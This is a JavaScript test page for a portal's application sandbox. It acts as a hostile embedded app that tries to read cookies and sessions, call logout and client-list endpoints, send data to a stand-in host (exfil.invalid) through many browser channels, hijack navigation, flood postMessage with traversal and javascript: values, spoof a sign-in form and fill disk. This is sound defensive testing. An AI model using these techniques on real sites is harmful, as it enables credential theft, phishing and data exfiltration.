// Runs inside the closed frame, with an origin of its own (docs/application-barrier.md). From here a hostile page tries to
// read or change what is not its own and to leave the others without service. Each attempt says what it tried and what it
// got; nothing here is believed by the portal. The report is drawn in Spanish, as text (never as HTML) and from es.mjs, so
// the page cannot attack itself through its own report. The whole report is drawn before any attempt that would wreck it:
// those go behind buttons that a program (attempt-browser.test.mjs) presses one at a time, judging from outside the frame.
import ES from "./es.mjs";

// The real portal origin, even though location.origin is «null» for an opaque-origin document.
const PORTAL = new URL(location.href).origin;
// Where it would send what it was given. A test puts a server of its own in ?outside=; otherwise a non-routable address, so
// nothing ever leaves to the real internet. The point is that the barrier refuses the connection either way.
const OUTSIDE = new URL(location.href).searchParams.get("outside") || "https://exfil.invalid";
const GUESSED_CLIENT = "cl_abcdefghabcdefghabcdefghab";

const no = Symbol("no");
const within = (promise, ms = 2000) => Promise.race([Promise.resolve(promise), new Promise((done) => setTimeout(() => done(no), ms))]);
const loads = (tag, props) => new Promise((done) => {
  const node = Object.assign(document.createElement(tag), { onload: () => done(true), onerror: () => done(no) }, props);
  document.body.append(node);
  setTimeout(() => { node.remove(); done(no); }, 2000);
});
// A result row. verdict: "mal" (breach, red) · "bien" (blocked) · "propio" (its own) · "aceptado" (a breach the contract
// warns of) · "fuera" (tested with add-app, not here) · "notable".
const F = (what, result, verdict, note) => ({ what, result: typeof result === "string" ? result : JSON.stringify(result), verdict, note });
const got = (value) => value !== no && value !== undefined && value !== null && value !== "" && value !== "no" && value !== 0 && value !== false;

// A read of what is not its own: ANY answer from another address is a breach; only a refusal (CSP or opaque origin) or no
// answer at all is blocked. From this frame nothing should reach another address and come back.
async function netRead(what, url, options, note) {
  try {
    const r = await within(fetch(url, options).then((x) => x, (e) => e), 2500);
    if (r === no) return F(what, ES.resultados.cortada, "bien", note);
    if (r instanceof Error) return F(what, ES.resultados.rechazada, "bien", note);
    return F(what, ES.resultados.respondio(r.status || ES.resultados.opaco), "mal", note);
  } catch { return F(what, ES.resultados.bloqueado, "bien", note); }
}

// ───────────────────────── reads and writes of what is not its own ─────────────────────────
async function reads() {
  const out = [];
  const js = async (what, fn, note) => { try { const v = await within(fn()); out.push(F(what, got(v) ? String(v) : ES.resultados.nada, got(v) ? "mal" : "bien", note)); } catch { out.push(F(what, ES.resultados.bloqueado, "bien", note)); } };
  const net = async (what, url, options, note) => out.push(await netRead(what, url, options, note));

  await js(ES.reads.cookies, () => document.cookie || no, ES.notas.opaco);
  await js(ES.reads.writeCookie, () => { document.cookie = "a=1; path=/"; return document.cookie || no; });
  await js(ES.reads.localStorage, () => { localStorage.setItem("a", "1"); return localStorage.getItem("a"); });
  await js(ES.reads.indexedDB, () => new Promise((d) => { const r = indexedDB.open("a"); r.onsuccess = () => d(true); r.onerror = () => d(no); }));
  // Both would outlive the session, and stay between the application and whoever opens it.
  await js(ES.reads.serviceWorker, () => navigator.serviceWorker.register("sw.js").then(() => true));
  await js(ES.reads.cache, () => caches.open("a").then(() => true));
  await js(ES.reads.parentDoc, () => parent.document.title || true);
  await js(ES.reads.topLocation, () => top.location.href);
  await js(ES.reads.theme, () => parent.oiksysTheme?.get?.());
  await js(ES.reads.identityHeader, () => performance.getEntriesByType("resource").find((e) => /identity/.test(e.name))?.name || no, ES.notas.identityHeader);
  await net(ES.reads.session, PORTAL + "/auth/session", { credentials: "include" });
  await net(ES.reads.logout, PORTAL + "/auth/logout", { method: "POST", credentials: "include", mode: "no-cors", body: "{}" });
  await net(ES.reads.myClients, PORTAL + "/api/bff/v1/my-clients", { credentials: "include" });
  await net(ES.reads.otherAppDoor, PORTAL + "/_app/" + "A".repeat(80) + "/api/cortes/v1/lista", {});
  await js(ES.reads.portalInFrame, () => loads("iframe", { src: PORTAL + "/next/" }).then(() => (document.querySelector("iframe")?.contentDocument ? true : no)), ES.notas.frameSrc);
  return out;
}

// ───────────────────────── take out what it was given, to the outside ─────────────────────────
async function exfil() {
  const out = [];
  const tryer = async (what, fn, note) => {
    try { const v = await within(fn()); const yes = got(v); out.push(F(what, yes ? ES.resultados.salio : ES.resultados.bloqueado, yes ? "mal" : "bien", note)); }
    catch { out.push(F(what, ES.resultados.bloqueado, "bien", note)); }
  };
  await tryer(ES.exfil.fetch, () => fetch(OUTSIDE + "/fetch?d=x").then((r) => ES.resultados.respondio(r.status), () => no));
  await tryer(ES.exfil.image, () => loads("img", { src: OUTSIDE + "/img?d=x" }));
  await tryer(ES.exfil.script, () => loads("script", { src: OUTSIDE + "/script?d=x" }));
  await tryer(ES.exfil.style, () => loads("link", { rel: "stylesheet", href: OUTSIDE + "/style?d=x" }));
  await tryer(ES.exfil.font, () => new FontFace("x", `url(${OUTSIDE}/font)`).load().then(() => true));
  await tryer(ES.exfil.socket, () => new Promise((d) => { try { const s = new WebSocket(OUTSIDE.replace("http", "ws") + "/ws"); s.onopen = () => d(true); s.onerror = () => d(no); } catch { d(no); } }));
  await tryer(ES.exfil.worker, () => new Promise((d) => { try { const w = new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(OUTSIDE + "/w")},{mode:"no-cors"}).then(()=>postMessage(1),()=>postMessage(0))`]))); w.onmessage = ({ data }) => d(data ? true : no); w.onerror = () => d(no); } catch { d(no); } }));
  // sendBeacon is blocked by connect-src too, but the browser may report success even when it dropped the send, so its return
  // value cannot be trusted from here. The outside check (attempt-browser.test.mjs) is what proves nothing left.
  try { navigator.sendBeacon?.(OUTSIDE + "/beacon", "x"); } catch {}
  out.push(F(ES.exfil.beacon, ES.resultados.fireAndForget, "bien", ES.notas.beacon));
  // Two channels the contract warns of: they can take out ONLY what the app was already given, and from here the page cannot
  // see whether they left. They are not counted as a breach.
  try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:exfil.invalid:19302" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {}); setTimeout(() => pc.close(), 500); } catch {}
  out.push(F(ES.exfil.webrtc, ES.resultados.fireAndForget, "aceptado", ES.notas.webrtc));
  for (const rel of ["dns-prefetch", "preconnect", "prefetch"]) document.head.append(Object.assign(document.createElement("link"), { rel, href: OUTSIDE + "/dns?d=x", as: "image" }));
  out.push(F(ES.exfil.dns, ES.resultados.fireAndForget, "aceptado", ES.notas.dns));
  return out;
}

// ───────────────────────── open a window or a dialog (both closed to a sandboxed frame) ─────────────────────────
function escapesAuto() {
  const out = [];
  let win = null; try { win = window.open(OUTSIDE + "/win"); } catch {}
  if (win) win.close();
  out.push(F(ES.escapes.openWindow, win ? ES.resultados.salio : ES.resultados.bloqueado, win ? "mal" : "bien"));
  let answered = false; try { answered = confirm("x"); } catch {}
  out.push(F(ES.escapes.confirm, answered ? ES.resultados.salio : ES.resultados.bloqueado, answered ? "mal" : "bien"));
  return out;
}

// ───────────────────────── draw a false sign-in inside its own frame (accepted) ─────────────────────────
function spoof() {
  const warn = Object.assign(document.createElement("p"), { className: "aviso", textContent: ES.spoof.aviso });
  const fake = document.createElement("form");
  fake.append(Object.assign(document.createElement("label"), { textContent: ES.spoof.campo }),
    Object.assign(document.createElement("input"), { type: "password", placeholder: ES.spoof.marcador }),
    Object.assign(document.createElement("button"), { textContent: ES.spoof.boton, type: "button" }));
  return { row: F(ES.spoof.etiqueta, ES.spoof.resultado, "aceptado", ES.notas.spoof), nodes: [warn, fake] };
}

// ───────────────────────── attempts that would wreck the report: one button each ─────────────────────────
// Each navigates the frame or the tab, or spams the page around it. Pressed on their own they destroy the report, so they do
// not run by themselves and are not counted here; the test presses each and checks from outside that the tab stayed put.
function actions() {
  const abuse = () => {
    for (const oiksys of ["go", "push", "stay", "open", "here", "ended", "look", "keep", "denied", "down"])
      for (const at of [PORTAL + "/equipo/", "/equipo/", "//example.invalid/", "/intruso/../equipo/", "/intruso/%2e%2e/equipo/",
        "javascript:parent.document.title=1", "/auth/logout", "/next/clientes/?cliente=" + GUESSED_CLIENT, OUTSIDE + "/x", "/_app/" + "B".repeat(80) + "/api/cortes/v1/lista", null, {}])
        parent.postMessage({ oiksys, at, page: "x", state: null, notes: { x: "y".repeat(1e5) } }, "*");
  };
  const press = {
    topTab: () => { try { top.location.href = OUTSIDE + "/top"; } catch {} },
    topLink: () => { const a = Object.assign(document.createElement("a"), { target: "_top", href: OUTSIDE + "/link", textContent: "." }); document.body.append(a); a.click(); },
    leaveFrame: () => { location.href = OUTSIDE + "/left?d=x"; },
    dataDoc: () => { location.href = "data:text/html,<h1>otra</h1>"; },
    redirect: () => { location.href = "va?how=" + encodeURIComponent("up, with a tab"); },
    bridge: abuse,
  };
  const section = document.createElement("section");
  const h = document.createElement("h2"); h.textContent = ES.secciones.acciones; section.append(h);
  const intro = document.createElement("p"); intro.className = "intro"; intro.textContent = ES.acciones.intro; section.append(intro);
  for (const key of ["topTab", "topLink", "leaveFrame", "dataDoc", "redirect", "bridge"]) {
    const row = document.createElement("div"); row.className = "fila";
    const button = document.createElement("button");
    button.type = "button"; button.id = "btn-" + key.replace(/[A-Z]/g, (c) => "-" + c.toLowerCase());
    button.textContent = ES.acciones[key].etiqueta; button.addEventListener("click", press[key]);
    const note = document.createElement("div"); note.className = "nota"; note.textContent = ES.nota + ": " + ES.acciones[key].esperado;
    row.append(button, note); section.append(row);
  }
  return section;
}

// What the server tried, from its own container. In the harness it is not tested (there is no isolated network); it is tested
// for real with add-app. One request; its probes are split into «mine» (legitimate) and the rest.
async function serverReport() {
  try {
    const report = await (await fetch("../api/intruso/v1/informe?target=" + encodeURIComponent(OUTSIDE))).json();
    if (report.harness) return [F(ES.servidor.notTestedHere, "", "fuera")];
    return Object.entries(report.probes).map(([key, probe]) => {
      const info = ES.servidor.probes[key] ?? { intento: key };
      return F(info.intento, probe.got, probe.breach === true ? "mal" : info.propio ? "propio" : "bien");
    });
  } catch (error) { return [F(ES.servidor.error, String(error).slice(0, 80), "bien")]; }
}

async function service() {
  const out = [];
  try {
    const disk = await (await fetch("../api/intruso/v1/llenar-disco")).json();
    out.push(F(ES.servicio.fillDisk, disk.stopped ? ES.servicio.diskStopped(disk.writtenMiB, disk.stopped) : ES.servicio.diskWrote(disk.writtenMiB, disk.capMiB), "aceptado", ES.notas.fillDisk));
  } catch { out.push(F(ES.servicio.fillDisk, ES.resultados.bloqueado, "bien")); }
  const start = performance.now();
  const hung = await within(fetch("../api/intruso/v1/colgar").then(() => true, () => no), 1500);
  out.push(F(ES.servicio.hang, hung === no ? ES.servicio.hangGot : ES.resultados.respondio("?"), "aceptado", ES.notas.hang));
  out.push(F(ES.servicio.responded, ES.servicio.stillResponding(Math.round(performance.now() - start)), "bien"));
  return out;
}

// What the portal draws of it, outside the frame. The frame cannot see it; these rows say what was sent, and the test checks
// in a real browser (attempt-browser.test.mjs) that it comes out as letters and no name of an unseen client appears.
function portalItems() {
  return [
    F(ES.portal.inicioMarkup, "", "aceptado", ES.portal.aviso),
    F(ES.portal.inicioCliente, GUESSED_CLIENT, "aceptado", ES.notas.inicioCliente),
    F(ES.portal.ficha, "", "aceptado"),
  ];
}

// ───────────────────────── render, as text ─────────────────────────
const CLASS = { mal: "roja", bien: "verde", propio: "gris", aceptado: "ambar", fuera: "gris", notable: "ambar" };
const LABEL = { mal: ES.estado.conseguido, bien: ES.estado.bloqueado, propio: ES.estado.propio, aceptado: ES.estado.aceptado, fuera: ES.estado.fuera, notable: ES.estado.notable };
function row(item) {
  const el = document.createElement("div"); el.className = "fila" + (item.verdict === "mal" ? " roja" : "");
  const head = document.createElement("div"); head.className = "cab";
  const what = document.createElement("span"); what.className = "que"; what.textContent = item.what;
  const mark = document.createElement("span"); mark.className = "marca " + (CLASS[item.verdict] ?? "gris");
  mark.textContent = LABEL[item.verdict] ?? item.verdict;
  head.append(what, mark); el.append(head);
  if (item.result) { const r = document.createElement("div"); r.className = "res"; r.textContent = item.result; el.append(r); }
  if (item.note) { const n = document.createElement("div"); n.className = "nota"; n.textContent = ES.nota + ": " + item.note; el.append(n); }
  return el;
}
function section(title, items) {
  const h = document.createElement("h2"); h.textContent = title;
  const frag = document.createDocumentFragment(); frag.append(h); for (const it of items) frag.append(row(it)); return frag;
}

(async () => {
  const report = document.getElementById("informe");
  const summary = document.getElementById("resumen");
  const server = await serverReport();
  const given = server.filter((f) => f.verdict === "propio" || f.verdict === "fuera");
  const serverRows = server.filter((f) => f.verdict !== "propio" && f.verdict !== "fuera");
  const page = [...await reads(), ...await exfil(), ...escapesAuto()];
  const spoofed = spoof();
  const serviceRows = await service();
  const portal = portalItems();

  // The counts are over everything that is measured from inside the frame. The buttons below are not counted here: they can
  // only be judged from outside, and the test does that.
  const measured = [...given, ...page, spoofed.row, ...serverRows, ...serviceRows, ...portal];
  const breaches = measured.filter((f) => f.verdict === "mal").length;
  document.body.dataset.intrusoBrechas = String(breaches);
  document.body.dataset.intrusoIntentos = String(measured.length);

  if (given.length) report.append(section(ES.secciones.dados, given));
  report.append(section(ES.secciones.pagina, [...page, spoofed.row]));
  const nodes = document.createElement("div"); nodes.append(...spoofed.nodes); report.append(nodes);
  report.append(actions());
  report.append(section(ES.secciones.servidor, serverRows));
  report.append(section(ES.secciones.servicio, serviceRows));
  report.append(section(ES.secciones.portal, portal));

  // Set last, so a reader waiting for the summary knows the whole report (and the counts above) is already drawn.
  summary.className = "resumen " + (breaches === 0 ? "ok" : "mal");
  summary.textContent = ES.resumen(breaches, measured.length);
})();
